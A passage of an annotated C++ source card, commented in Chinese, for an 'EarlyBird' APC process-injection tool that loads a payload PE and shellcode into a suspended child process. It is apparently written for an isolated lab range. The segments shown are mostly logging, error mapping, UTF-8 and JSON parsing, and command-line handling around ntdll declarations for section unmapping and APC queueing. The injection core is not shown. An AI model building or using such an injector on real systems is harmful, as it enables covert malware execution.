// ntdll 原生 API 使用 NTAPI 调用约定并返回 NTSTATUS（LONG，>=0 表示成功）。
// 用函数指针类型声明并在运行时经 GetProcAddress 绑定，因此构建命令无需额外链接 ntdll.lib。
using PfnNtQueryInformationProcess = NTSTATUS(NTAPI*)(HANDLE, int, PVOID, ULONG, PULONG);
using PfnNtReadVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PfnNtUnmapViewOfSection = NTSTATUS(NTAPI*)(HANDLE, PVOID);
using PfnNtQueueApcThread = NTSTATUS(NTAPI*)(HANDLE, void (NTAPI*)(PVOID, PVOID, PVOID),
                                              PVOID, PVOID, PVOID);
// 本卡判读的 NTSTATUS 取值：0 成功；0xC0000004 输出长度不符、0xC000000D 参数非法（均按 E_VERIFY，退出码 3）；
// 0xC0000022 拒绝访问（按 E_PERM，退出码 4）；其余失败值按 E_INTERNAL（退出码 2）。
constexpr NTSTATUS kStatusSuccess = 0;
constexpr NTSTATUS kStatusInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);
constexpr NTSTATUS kStatusInvalidParameter = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kStatusAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
// NTSTATUS 是有符号 LONG：SEVERITY_SUCCESS / SEVERITY_INFORMATIONAL（>=0）才算成功，不能只与 0 比较。
inline bool NtSuccess(NTSTATUS st) { return st >= 0; }
```
条件：见卡头前提；只需能在隔离靶场用 `构建：` 命令编译本单文件，不依赖卡外头文件。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发。

### 2. 日志级别过滤与 JSON Lines 输出

本段实现 D02 第 4 节的日志：`level_value` 把级别字符串映射为 0–3 的序号（非枚举值返回 -1），全局阈值 `g_log_level` 由 `main` 在配置合并后设置；`emit_log` 按阈值过滤后把 `msg` 截断到 256 字符，做 JSON 字符串转义，用与 locale 无关的历法算法生成 RFC 3339 UTC 毫秒时间戳，再按固定字段拼成一行 JSON 写入 `stderr`。日志写入失败只表现为缺少日志行，不改变退出码；`err` 字段只由内部固定短码拼成，不含外部输入。

```cpp
// EarlyBird注入.cpp 第 2/14 段：日志级别过滤与 stderr JSON Lines 输出
// ---------- D02 第 4 节日志（stderr，JSON Lines）与错误码分类 ----------

// 全局日志阈值：取 level_value 的数值（0=DEBUG、1=INFO、2=WARN、3=ERROR），由 main 完成四层配置合并后设置；
// 默认 1（INFO），保证配置加载阶段与 fatal 错误仍能输出。
int g_log_level = 1;  // INFO
// 把级别字符串映射为可比较的序号。
// 输入：D02 定义的级别字符串；返回：DEBUG=0、INFO=1、WARN=2、ERROR=3，其余返回 -1。
// -1 同时被 main 用作"log_level 非枚举按 E_ARG 退出 1"的判断依据。
int level_value(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    return !std::strcmp(s, "ERROR") ? 3 : -1;
}
// 仅按 D02 第 4 节输出固定字段；msg 截断到 256 字符，不打印桩字节或凭据。
// 输入：level 为级别字符串；event 为事件名；rc 为 0–4 退出码分类；msg 为单行摘要（超 256 字符截断）；
//       err 为可选错误短码明细（非空才输出 err 字段）；bytes/duration_ms 为可选计数（<0 不输出）。
// 输出：向 stderr 写一行完整 JSON 对象；低于 g_log_level 的日志直接丢弃。
// 返回：无。失败分支：stderr 写失败仅导致该行缺失，不改变程序流程与退出码。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1, long long duration_ms = -1) {
    // 级别过滤：按序号比较，低于当前配置阈值的日志不输出。
    if (level_value(level) < g_log_level) return;
    // 截断到 256 字符（D02 msg 上限），再逐字节转义；esc 为转义后的 msg。
    std::string m = msg.size() > 256 ? msg.substr(0, 256) : msg, esc;
    // JSON 字符串转义：双引号与反斜杠加反斜杠前缀，\n/\r/\t 用短转义，其余 <0x20 的控制字符写成 \u00xx；
    // 0x80 以上的字节属于 UTF-8 多字节序列，原样透传以保持中文可见。
    for (unsigned char c : m) {  // JSON 字符串转义；UTF-8 多字节原样透传
        if (c == '"' || c == '\\') { esc += '\\'; esc += static_cast<char>(c); }
        else if (c == '\n') esc += "\\n"; else if (c == '\r') esc += "\\r";
        else if (c == '\t') esc += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); esc += b; }
        else esc += static_cast<char>(c);
    }
    // FILETIME 自 1601 年起算；减 116444736000000000 个 100ns 得 Unix 毫秒，
    // 再用与 locale 无关的 civil-from-days 算法输出 RFC 3339 UTC 毫秒（带 Z）。
    FILETIME ft{}; GetSystemTimeAsFileTime(&ft);
    // FILETIME 拆成两个 32 位部分再合成 64 位值，避免结构对齐差异；除以 10000 把 100ns 单位换成毫秒。
    ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    const std::uint64_t ms = (u.QuadPart - 116444736000000000ULL) / 10000ULL;
    // 以下 8 行是 civil-from-days 历法换算：z 为自 1970-01-01 起的天数偏移，era 为 400 年周期序号，
    // doe/yoe/doy 依次为周期内天数、年内日序，mp/mo 把 3 月当作年首换算月份，yr 为年份，rem 为当日毫秒数。
    const std::int64_t z = static_cast<std::int64_t>(ms / 86400000ULL) - 719468;
    const std::int64_t era = (z >= 0 ? z : z - 146096) / 146097;
    const std::uint64_t doe = static_cast<std::uint64_t>(z - era * 146097);
    const std::uint64_t yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    const std::uint64_t doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    const std::uint64_t mp = (5 * doy + 2) / 153;
    const std::int64_t mo = static_cast<std::int64_t>(mp) + (mp < 10 ? 3 : -9);
    const std::int64_t yr = static_cast<std::int64_t>(yoe) + era * 400 + (mo <= 2 ? 1 : 0);
    const std::uint64_t rem = ms % 86400000ULL, d = doy - (153 * mp + 2) / 5 + 1;
    char ts[40];
    // 40 字节足以容纳固定 24 字符的 "YYYY-MM-DDTHH:MM:SS.mmmZ" 加结尾 NUL；时分秒毫秒均由当日毫秒数 rem 换算。
    std::snprintf(ts, sizeof(ts), "%04lld-%02lld-%02lldT%02lld:%02lld:%02lld.%03lluZ",
        static_cast<long long>(yr), static_cast<long long>(mo), static_cast<long long>(d),
        static_cast<long long>(rem / 3600000ULL), static_cast<long long>((rem % 3600000ULL) / 60000ULL),
        static_cast<long long>((rem % 60000ULL) / 1000ULL), static_cast<unsigned long long>(rem % 1000ULL));
    // 按 D02 第 4 节字段顺序拼装：ts、level、component（固定 earlybird）、event、session_id/task_id（固定空串）、
    // rc、msg；可选字段只在其有值时追加，保持与 D02 日志 schema 一致。
    std::string line = std::string("{\"ts\":\"") + ts + "\",\"level\":\"" + level +
        "\",\"component\":\"earlybird\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + esc + "\"";
    // err 只来自内部固定短码（E_* 与 err_win32/err_nt 拼装），不含用户输入，故不再做转义。
    if (!err.empty()) line += ",\"err\":\"" + err + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
    // 一次写出整行并立即 fflush：子进程被终止或程序异常返回时，缓冲里的日志不会丢在用户态缓冲区。
    std::fprintf(stderr, "%s}\n", line.c_str()); std::fflush(stderr);
}
```
条件：见卡头前提；本段无额外前提，日志固定写 `stderr`，不写文件。
检测/噪声：日志是本程序自产记录，不是系统遥测；每条为一行 JSON，按 `level`、`event`、`rc`、`err` 过滤，`msg` 含 PID/TID 与远程地址，属本机操作留痕。

### 3. Win32/NTSTATUS 退出码分类与错误明细拼装

本段把 Win32 错误码与 NTSTATUS 统一映射为 D02 第 5 节的退出码（1 参数/未找到、3 校验、4 权限、其余 2）和短码（`E_PERM`/`E_NOT_FOUND`/`E_ARG`/`E_VERIFY`/`E_INTERNAL`），并提供 `err_win32`、`err_nt` 两个纯字符串拼装函数供日志的 `err` 字段使用。两个 `*_rc` 与两个 `*_short` 的分档必须一一对应；成功的 NTSTATUS 不会传入这些函数，调用方先用 `NtSuccess` 判定。

```cpp
// EarlyBird注入.cpp 第 3/14 段：Win32 错误与 NTSTATUS 到 D02 退出码/短码的映射
// 分类口径沿用 D02 第 5 节：0 成功；1 参数/未找到；2 内部错误/超时；3 校验失败；4 权限不足。

// 把 Win32 错误码归入退出码。
// 输入：GetLastError 返回的错误码；返回：4（拒绝访问）、1（文件/路径不存在或参数非法）、2（其余按 E_INTERNAL）。
int win32_rc(DWORD e) {
    return e == ERROR_ACCESS_DENIED ? 4 :
           (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND || e == ERROR_INVALID_PARAMETER) ? 1 : 2;
}
// 把 Win32 错误码映射为 D02 第 5.2 节短码，与 win32_rc 的分档一一对应：
// 拒绝访问 E_PERM；文件/路径不存在 E_NOT_FOUND；参数非法 E_ARG；其余 E_INTERNAL。
// 返回：静态字符串，供 err_win32 写入日志的 err 字段。
const char* win32_short(DWORD e) {
    return e == ERROR_ACCESS_DENIED ? "E_PERM" :
           (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) ? "E_NOT_FOUND" :
           (e == ERROR_INVALID_PARAMETER ? "E_ARG" : "E_INTERNAL");
}
// 把失败的 NTSTATUS 归入退出码。
// 输入：负数 NTSTATUS（调用方已用 NtSuccess 排除成功值）；返回：拒绝访问 4(E_PERM)，
// 信息长度不符/参数非法 3(E_VERIFY)，其余 2(E_INTERNAL)。
int nt_rc(NTSTATUS st) {
    return st == kStatusAccessDenied ? 4 :
           (st == kStatusInfoLengthMismatch || st == kStatusInvalidParameter) ? 3 : 2;
}
// 把失败的 NTSTATUS 映射为短码，与 nt_rc 的分档一致；返回静态字符串（E_PERM/E_VERIFY/E_INTERNAL）。
const char* nt_short(NTSTATUS st) {
    return st == kStatusAccessDenied ? "E_PERM" :
           ((st == kStatusInfoLengthMismatch || st == kStatusInvalidParameter) ? "E_VERIFY" : "E_INTERNAL");
}
// 拼装 Win32 失败的 err 明细，格式 "<短码>: Win32=<十进制错误码>"。
// 只记错误码整数而不调 FormatMessage，避免不同系统语言下错误文本不一致导致日志无法比对。
std::string err_win32(const char* code, DWORD e) {
    return std::string(code) + ": Win32=" + std::to_string(e);
}
// 拼装 NTSTATUS 失败的 err 明细，格式 "<短码>: NTSTATUS=0x%08X"。
// 按 8 位十六进制输出保留原始状态值（如 0xC0000022），便于按 D02 短码与 NTSTATUS 检索。
std::string err_nt(const char* code, NTSTATUS st) {
    char b[16]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<unsigned>(st));
    return std::string(code) + ": NTSTATUS=" + b;
}
```
条件：见卡头前提；本段为纯映射函数，无系统调用，也不创建子进程。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发。

### 4. UTF-8 校验与 UTF-8/UTF-16 转换

本段提供路径与配置文本的编码处理：`utf8_valid` 严格按 RFC 3629 检查字节串，拒绝截断序列、非续字节、过长编码、越界码点与 UTF-16 代理项；`utf8_to_wide` 在非空、不超过 260 字符且合法 UTF-8 的前提下把路径转为 UTF-16，失败返回 `false` 由调用方按 `E_ARG` 退出 1；`wide_to_utf8` 只用于把宽字符路径转回 UTF-8 写进日志（如 `selftest.log`），输入为空指针或空串（首次换算长度为 0）时返回空串，第二次换算的返回值未单独判断。

```cpp
// EarlyBird注入.cpp 第 4/14 段：UTF-8 合法性校验与 UTF-8/UTF-16 转换（Windows 宽字符路径）
// ---------- UTF-8 校验与 UTF-16 转换（Windows 宽字符路径） ----------

// 严格校验字节串是否为合法 UTF-8（RFC 3629）。
// 输入：配置文本或路径的字节串；返回：true 合法；false 表示遇到非法首字节、截断序列、非续字节、
//       过长编码、超过 U+10FFFF 的码点或 UTF-16 代理项区（U+D800–U+DFFF）。
// 用途：解析 JSON 与转宽字符前先挡掉非法编码，对应 E_JSON（退出码 3）或 E_ARG（退出码 1）。
bool utf8_valid(const std::string& s) {
    std::size_t i = 0;
    while (i < s.size()) {
        // 取首字节：0x00–0x7F 为 ASCII，直接前进；否则按前导位模式判定 2/3/4 字节序列，不匹配则为 0。
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        const std::size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                              (c & 0xF8) == 0xF0 ? 4 : 0;
        // n==0 表示非法首字节（如孤立续字节、0xC0/0xC1、0xF8 以上）；剩余字节不足 n 说明序列被截断。
        if (!n || i + n > s.size()) return false;
        // 剥掉首字节的前导标记位得到码点初值，再逐个并入后续字节的低 6 位。
        std::uint32_t cp = c & (n == 2 ? 0x1F : n == 3 ? 0x0F : 0x07);
        for (std::size_t k = 1; k < n; ++k) {
            const unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;   // 续字节必须是 10xxxxxx，否则序列非法
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码（如用 2 字节表示 0x80 以下）、超过 Unicode 上限的码点以及 UTF-16 代理项区。
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// 把 UTF-8 字符串转为 UTF-16，供 CreateFileW / CreateProcessW 等宽字符 API 使用。
// 输入：s 为 UTF-8 字节串；约束：非空、长度不超过 kMaxPathChars(260) 且必须是合法 UTF-8。
// 输出：out 写入转换后的宽字符串（不含结尾 NUL）。
// 返回：true 成功；false 表示空串、超长、非法 UTF-8 或 MultiByteToWideChar 失败（调用方按 E_ARG 处理）。
bool utf8_to_wide(const std::string& s, std::wstring& out) {
    // 先做长度与编码校验：空路径、超过 260 字符或乱码都不进入转换 API。
    if (s.empty() || s.size() > kMaxPathChars || !utf8_valid(s)) return false;
    // 第一次调用只取所需 wchar_t 个数（不含结尾 NUL）；MB_ERR_INVALID_CHARS 要求严格 UTF-8，n<=0 即失败。
    const int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;
    // 按所需长度分配缓冲后第二次调用做实际转换；返回值不等于 n（含截断）一律视为失败。
    out.assign(static_cast<std::size_t>(n), L'\0');
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), &out[0], n) == n;
}
// 把以 NUL 结尾的 UTF-16 字符串转为 UTF-8，仅用于日志里回显路径（如 selftest.log 的 payload 字段）。
// 输入：宽字符串指针，可为 nullptr；返回：UTF-8 字符串，空指针、空串或首次换算失败返回空串。
// 失败分支：第二次 WideCharToMultiByte 的返回值未单独判断，属日志回显用途，不参与任何路径或校验判定。
std::string wide_to_utf8(const wchar_t* s) {
    if (!s) return "";
    // 长度参数传 -1 让 API 自行数到结尾 NUL；返回值含结尾 NUL，因此 n<=1 表示空串。
    const int n = WideCharToMultiByte(CP_UTF8, 0, s, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 1) return "";
    // 目标缓冲长度取 n-1（不含 NUL），第二次调用同样只写 n-1 字节，避免把结尾 NUL 带进字符串内容。
    std::string out(static_cast<std::size_t>(n - 1), '\0');
    WideCharToMultiByte(CP_UTF8, 0, s, -1, &out[0], n - 1, nullptr, nullptr);
    return out;
}
```
条件：见卡头前提；本段不访问文件与进程，仅处理内存中的字符串。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发。

### 5. 严格 JSON 对象解析器

本段是配置文件的解析核心：`JsonConfig` 保存三个已知字段的值、`has_*` 标记与未知字段计数；`JsonParser` 以递归下降方式只接受顶层对象，已知字段（`payload_pe`/`payload_path`、`shellcode_file`、`log_level`）只接受字符串，未知字段按 JSON 语法跳过并计数。失败分两类：`Syntax`（缺冒号/逗号、未转义控制字符、非法转义、尾随内容或嵌套超过 32 层）对应 `E_JSON`，`Type`（已知字段重复出现或值不是字符串）对应 `E_VERIFY`，两者在调用方都映射为退出码 3。

```cpp
// EarlyBird注入.cpp 第 5/14 段：严格 JSON 对象解析器与已知字段容器
// ---------- 严格 JSON 对象解析（RFC 8259：拒绝 BOM/重复键/控制字符/尾随内容） ----------

// JSON 层解析结果容器：has_* 记录字段是否在 JSON 中出现过（供四层合并判断 JSON 层是否提供了值），
// 同时被解析器用作重复键检测依据：同一字段第二次出现即拒绝（E_VERIFY）。
struct JsonConfig {
    bool has_payload = false, has_shellcode = false, has_log_level = false;
    std::string payload, shellcode, log_level;   // 三个已知字段的字符串值；payload_pe 与 payload_path 都写入 payload
    std::size_t unknown_count = 0;               // 未知字段个数，由 main 汇总为一次 config.unknown 告警
};
// 解析结果三态：Ok 成功；Syntax 语法/结构错误（调用方按 E_JSON 退出 3）；Type 已知字段类型不符或重复键（E_VERIFY，退出 3）。
enum class JsonResult { Ok, Syntax, Type };
// 严格对象解析：拒绝 BOM（调用方先查）、重复键、未转义控制字符与尾随内容；未知字段按 JSON 语法跳过。
class JsonParser {
public:
    // 构造函数：绑定待解析文本的引用；文本缓冲（std::string text）由调用方持有，生命周期须覆盖整个 parse 调用。
    explicit JsonParser(const std::string& t) : s_(t) {}
    // 解析顶层 JSON 对象并填充 out。
    // 输入：s_ 中的完整文本（调用方已检查 BOM 与整体 UTF-8 合法性）；输出：out 的字段值、has_* 标记与 unknown_count。
    // 返回：Ok 成功；Syntax 表示顶层不是对象、键值语法错误、缺逗号/冒号、截断或对象结束后还有多余字符；
    //       Type 表示已知字段重复（含 payload_pe 与 payload_path 同时出现）或值不是字符串。
    // 失败时 out 可能已写入前面解析成功的字段，调用方直接返回 3，不合并部分结果。
    JsonResult parse(JsonConfig& out) {
        // 跳过前导空白后第一个字符必须是 '{'；空文档、数组、标量等顶层非对象一律按语法错误拒绝。
        ws(); if (p_ >= s_.size() || s_[p_] != '{') return JsonResult::Syntax;
        ++p_; ws();
        // 空对象 "{}"：消耗右花括号后进入收尾检查（确认对象之后没有尾随内容）。
        if (p_ < s_.size() && s_[p_] == '}') { ++p_; return finish(); }
        for (;;) {
            // 每轮先读键名（必须是字符串），再要求紧接冒号并跳过冒号后的空白；任一不符即语法错误。
            std::string key;
            if (!parse_string(key)) return JsonResult::Syntax;
            ws(); if (p_ >= s_.size() || s_[p_] != ':') return JsonResult::Syntax;
            ++p_; ws();
            // 键名分派：payload_pe 与兼容写法 payload_path 都落到 payload；其余两个键按 D02 命名映射。
            // dst/flag 均为空表示未知字段，走 skip_value 跳过其值并计数。
            std::string* dst = nullptr; bool* flag = nullptr;
            if (key == "payload_pe" || key == "payload_path") { dst = &out.payload; flag = &out.has_payload; }
            else if (key == "shellcode_file") { dst = &out.shellcode; flag = &out.has_shellcode; }
            else if (key == "log_level") { dst = &out.log_level; flag = &out.has_log_level; }
            if (dst) {
                // 已知字段：*flag 已为 true 说明同名字段二次出现（或 payload_pe 与 payload_path 并用），按重复键拒绝；
                // 值不是字符串（数字、对象、数组、true/false/null）同样按 Type 拒绝，对应 E_VERIFY。
                if (*flag || !parse_string(*dst)) return JsonResult::Type;  // 重复键或已知字段类型不符按 E_VERIFY
                *flag = true;
                // 未知字段：按 JSON 语法完整跳过一个值（不保存内容），并累计未知字段个数；跳过失败按语法错误。
            } else { if (!skip_value(0)) return JsonResult::Syntax; ++out.unknown_count; }
            // 值之后只允许 ','（继续下一对）或 '}'（结束对象）；缺逗号、尾随逗号或其他字符都按语法错误。
            ws(); if (p_ >= s_.size()) return JsonResult::Syntax;
            if (s_[p_] == ',') { ++p_; ws(); continue; }
            if (s_[p_] == '}') { ++p_; return finish(); }
            return JsonResult::Syntax;
        }
    }
private:
    const std::string& s_; std::size_t p_ = 0;   // s_：输入文本的引用；p_：当前读取位置游标（字节下标）
    // 对象结束后的收尾：跳过尾随空白并要求已到文本末尾，任何尾随内容（第二个对象、注释等）都按语法错误拒绝。
    // 返回：Ok（仅余空白）或 Syntax。
    JsonResult finish() { ws(); return p_ == s_.size() ? JsonResult::Ok : JsonResult::Syntax; }
    // 跳过 RFC 8259 定义的四种空白（空格、制表、回车、换行）；其他字符不属于空白（如 BOM），会留在游标处触发错误。
    void ws() { while (p_ < s_.size() && (s_[p_]==' '||s_[p_]=='\t'||s_[p_]=='\r'||s_[p_]=='\n')) ++p_; }
    // 读取 \u 后面的 4 位十六进制数并写入 v。
    // 返回：true 成功（v 为 0–0xFFFF）；false 表示剩余不足 4 字节或出现非十六进制字符。
    // 失败时游标可能已部分前进，但调用方会整体判失败，不会再复用该游标。
    bool hex4(std::uint32_t& v) {  // 处理 \uXXXX；代理项直接拒绝
        if (p_ + 4 > s_.size()) return false;
        v = 0;
        for (int i = 0; i < 4; ++i) {
            // 每读一位先左移 4 位，再按 '0'-'9'、'a'-'f'、'A'-'F' 三档折算成 0–15 并入；其他字符判失败。
            const char c = s_[p_++]; v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<std::uint32_t>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<std::uint32_t>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<std::uint32_t>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    // 解析一个 JSON 字符串写入 out（进入时游标应指向开头的双引号）。
    // 返回：true 成功；false 表示未以引号开头、出现未转义控制字符（<0x20）、非法转义、\u 后格式错误、
    //       \u 指向代理项（0xD800–0xDFFF，本卡配置用不到，不支持代理对）、或到文本末尾仍未闭合。
    bool parse_string(std::string& out) {
        if (p_ >= s_.size() || s_[p_] != '"') return false;
        ++p_; out.clear();
        while (p_ < s_.size()) {
            // 逐字节读取：未转义字符直接追加；'"' 表示字符串结束并成功返回。
            const unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 未转义控制字符非法
            if (c != '\\') { out += static_cast<char>(c); continue; }
            // 反斜杠转义：先确认后面还有字符，再按转义表处理单字符转义或 \uXXXX。
            if (p_ >= s_.size()) return false;
            const char e = s_[p_++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b'; else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n'; else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                // \uXXXX：拒绝代理项（本卡配置不含需代理对表示的字符）；其余码点按 UTF-8 的 1/2/3 字节长度编码。
                std::uint32_t cp = 0;
                if (!hex4(cp) || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
                if (cp < 0x80) out += static_cast<char>(cp);
                else if (cp < 0x800) { out += static_cast<char>(0xC0|(cp>>6)); out += static_cast<char>(0x80|(cp&0x3F)); }
                else { out += static_cast<char>(0xE0|(cp>>12)); out += static_cast<char>(0x80|((cp>>6)&0x3F)); out += static_cast<char>(0x80|(cp&0x3F)); }
            } else return false;
        }
        return false;
    }
    // 按 JSON 语法跳过一个值（用于未知字段），只校验语法不保存内容。
    // 输入：depth 为当前嵌套深度，顶层未知字段传 0；超过 32 层直接失败，防止深嵌套耗尽线程栈。
    // 返回：true 表示完整跳过一个合法值；false 表示语法错误或嵌套过深。对象/数组的元素递归调用本函数校验。
    bool skip_value(int depth) {  // depth<=32 防止未知字段深度嵌套造成栈过深
        if (depth > 32) return false;
        ws(); if (p_ >= s_.size()) return false;
        const char c = s_[p_];
        // 字符串：读入临时变量，复用 parse_string 做转义与闭合校验，内容丢弃。
        if (c == '"') { std::string ignored; return parse_string(ignored); }
        // 对象或数组：记住配对的结束符；空容器（"{}"/"[]"）直接消耗结束符，否则按"元素 (, 元素)*"循环。
        if (c == '{' || c == '[') {
            const char close = (c == '{') ? '}' : ']';
            ++p_; ws();
            if (p_ < s_.size() && s_[p_] == close) { ++p_; return true; }
            for (;;) {
                // 对象成员先读键名与冒号；数组元素没有键名，直接递归跳值。
                if (c == '{') { std::string k; if (!parse_string(k)) return false; ws(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_; }
                if (!skip_value(depth + 1)) return false;
                // 元素之间只接受 ','（继续下一个元素）或对应结束符（容器结束）；其他情况（含尾随逗号）判语法错误。
                ws(); if (p_ >= s_.size()) return false;
                if (s_[p_] == ',') { ++p_; ws(); continue; }
                if (s_[p_] == close) { ++p_; return true; }
                return false;
            }
        }
        // 三个字面量：用固定长度前缀比较，匹配即前进对应字节数（true/null 4 字节，false 5 字节）。
        if (!s_.compare(p_, 4, "true")) { p_ += 4; return true; }
        if (!s_.compare(p_, 5, "false")) { p_ += 5; return true; }
        if (!s_.compare(p_, 4, "null")) { p_ += 4; return true; }
        // 数字：可选负号、整数部分（单个 0 或 1–9 开头后跟任意数字，禁止前导零）、可选小数部分与指数部分。
        if (c == '-' || (c >= '0' && c <= '9')) {
            if (c == '-') ++p_;
            if (p_ >= s_.size()) return false;
            if (s_[p_] == '0') ++p_;   // 整数部分为单个 0，后面不能再跟数字（如 01 会被判非法）
            else if (s_[p_] >= '1' && s_[p_] <= '9') while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            else return false;
            // 小数部分：小数点后必须至少一位数字，否则判语法错误。
            if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
            // 指数部分：e/E、可选正负号、至少一位数字。
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) { ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false; while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
            return true;
        }
        // 其余字符（未加引号的裸词、']'、逗号等）不能作为值开头，判语法错误。
        return false;
    }
};
```
条件：见卡头前提；本段只解析内存中的文本，不读文件；输入文本须已去除 BOM 并通过 UTF-8 校验。
检测/噪声：无独立行为，随主流程（第 13 段「注入主链编排与挂起子进程创建」）触发。

### 6. 程序选项、命令行解析与用法输出

本段定义运行期选项 `Options`，并用 `parse_cli` 解析命令行：`--help` 立即返回并置位；`--selftest` 为无值开关；`--payload`、`--shellcode`、`--log-level`、`--config` 记录值并标记 `has_*`/`explicit_cfg`；`--mode`、`--apc` 原样保存，全部参数读完后统一校验是否在枚举内；`--wait-ms` 在读取处即刻用 `decimal_u32` 校验为 100–600000 的纯十进制数。任何缺值、未知参数、越界或非法枚举都写 `fatal`（`E_ARG`）并返回 1。

```cpp
// EarlyBird注入.cpp 第 6/14 段：程序选项结构、命令行解析与用法输出
// ---------- 配置、命令行与文件读取 ----------

// 运行期选项汇总：payload/shellcode/log_level 对应 D02 占位符字段，has_* 标记命令行是否显式给了值（供四层合并用）；
// mode/apc/wait_ms/selftest 是本卡自有选项，只从命令行读取，不设环境变量与 JSON 字段。
struct Options {
    std::string payload, shellcode, log_level;
    bool has_payload = false, has_shellcode = false, has_log_level = false;
    std::string mode = "alloc", apc = "queue";  // alloc|unmap；queue|nt
    std::uint32_t wait_ms = 5000;               // 等待子进程退出的超时毫秒，默认 5 秒
    bool selftest = false;                      // --selftest：只做静态校验与自检日志，不创建子进程
};

// 把十进制字符串严格解析为 uint32。
// 输入：s 为 NUL 结尾字符串；输出：out 写入解析值；返回：true 成功，false 表示空指针、空串、
//       含非数字字符或数值超出 32 位。
// 不跳过空白也不接受前导 '+' 或 '-'，"--wait-ms 5s"、" 5000" 之类写法按 E_ARG 拒绝。
bool decimal_u32(const char* s, std::uint32_t& out) {
    if (!s || !*s) return false;
    std::uint64_t v = 0;
    for (const char* p = s; *p; ++p) {
        // 逐字符只接受 '0'–'9'；用 64 位中间值累加并在超过 0xFFFFFFFF 时立即失败，避免回绕成小数值。
        if (*p < '0' || *p > '9') return false;
        v = v * 10 + static_cast<std::uint32_t>(*p - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<std::uint32_t>(v); return true;
}
// 读取环境变量，主名称未设置或为空串时回退到别名。
// 输入：primary 为 D02 首选变量名，alias 为兼容变量名（可为空）；返回：非空值；
//       未设置或空串返回 ""，空串按"未设置"处理，便于上层用 !empty() 判断该层是否提供了值。
std::string env_or(const char* primary, const char* alias = nullptr) {
    const char* v = std::getenv(primary);
    if (v && *v) return v;
    if (alias) { v = std::getenv(alias); if (v && *v) return v; }
    return "";
}
// 打印命令行用法到 stdout（--help 时调用，退出码 0）；内容为固定文本，不读取任何配置或环境变量。
void print_usage() {
    std::printf("Usage: EarlyBirdInjector --payload <PE32+_x64> --shellcode <stub.bin>\n"
        "  --payload/--shellcode/--config/--log-level DEBUG|INFO|WARN|ERROR\n"
        "  --mode alloc|unmap  --apc queue|nt  --wait-ms <100..600000>  --selftest  --help\n"
        "Config priority: CLI > CSKF_* env > JSON > CSKF_*_DEFAULT macro.\n");
}
// 解析命令行参数并填入 opt、cfg 与标志位。
// 输入：argc/argv（main 原样传入，argv[0] 跳过）；输出：opt 的四个自有选项与三个占位符字段及其 has_* 标记、
//       cfg 为 --config 的值、explicit_cfg 标记是否显式指定、help 标记是否请求帮助。
// 返回：0 成功（含 --help：此时 help=true 并立即停止解析，剩余参数不再校验）；
//       1 表示缺值、未知参数、--wait-ms 越界/非十进制或 --mode/--apc 不在枚举内，
//       失败时已按 D02 输出 fatal 日志（E_ARG），由 main 直接返回 1。
